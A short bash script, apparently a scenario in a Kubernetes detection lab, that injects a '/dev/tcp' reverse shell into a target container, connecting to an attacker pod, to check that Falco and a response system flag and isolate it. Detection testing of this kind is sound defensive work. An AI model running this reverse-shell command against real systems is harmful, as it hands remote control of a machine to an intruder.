#!/usr/bin/env bash
# Scenario 3: reverse shell to the attacker listener (MITRE T1059). LAB ONLY.
# The target connects back to attacker.attacker.svc:9001 and redirects its shell over the socket,
# which trips "Redirect STDOUT/STDIN to Network Connection in Container".
set -euo pipefail
cd "$(dirname "$0")" && . ./lib.sh

REV_HOST="attacker.${ATTACKER_NS}.svc"
REV_PORT="${REV_PORT:-9001}"

attack() {
  log "spawning reverse shell to ${REV_HOST}:${REV_PORT}"
  # Backgrounded inside the container; it redirects stdio to the TCP socket. The connection is what
  # Falco detects. The listener in the attacker pod logs whatever the shell sends.
  inject "bash -c 'bash -i >& /dev/tcp/${REV_HOST}/${REV_PORT} 0>&1 &' >/dev/null 2>&1"
  sleep 3
}

run_scenario 3 "Reverse shell to attacker" \
  "Redirect STDOUT/STDIN to Network Connection in Container" attack \
  KestrelFlagged KestrelIsolated KestrelEvidenceCollected KestrelTerminated
